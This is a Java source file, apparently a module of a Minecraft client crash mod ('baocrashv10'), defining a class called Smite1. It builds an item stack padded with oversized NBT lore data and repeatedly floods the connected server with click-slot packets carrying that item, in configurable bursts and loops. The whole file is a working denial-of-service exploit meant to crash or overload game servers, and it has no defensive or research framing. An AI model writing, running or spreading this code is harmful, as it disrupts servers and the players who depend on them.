package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicInteger; // Added

public class Smite1 {
    private static ScheduledExecutorService ex;
    public static void send(int packets, int size1, int size2, int count, int sleep, long loops) {
        if (ex != null && !ex.isShutdown()) ex.shutdownNow();
        NbtCompound root = new NbtCompound(); NbtList lore = new NbtList();
        for (int i = 0; i < size1; i++) {
            NbtCompound line = new NbtCompound(); line.putString("text", "A".repeat(Math.min(size2, 1024))); lore.add(line);
        }
        root.put("Lore", lore);
        ItemStack stack = new ItemStack(Items.NETHERITE_SWORD);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        AtomicInteger check = new AtomicInteger(0);
        ex = Executors.newSingleThreadScheduledExecutor();
        ex.scheduleWithFixedDelay(() -> {
            if (check.get() >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 37, 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
            check.getAndIncrement();
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }
}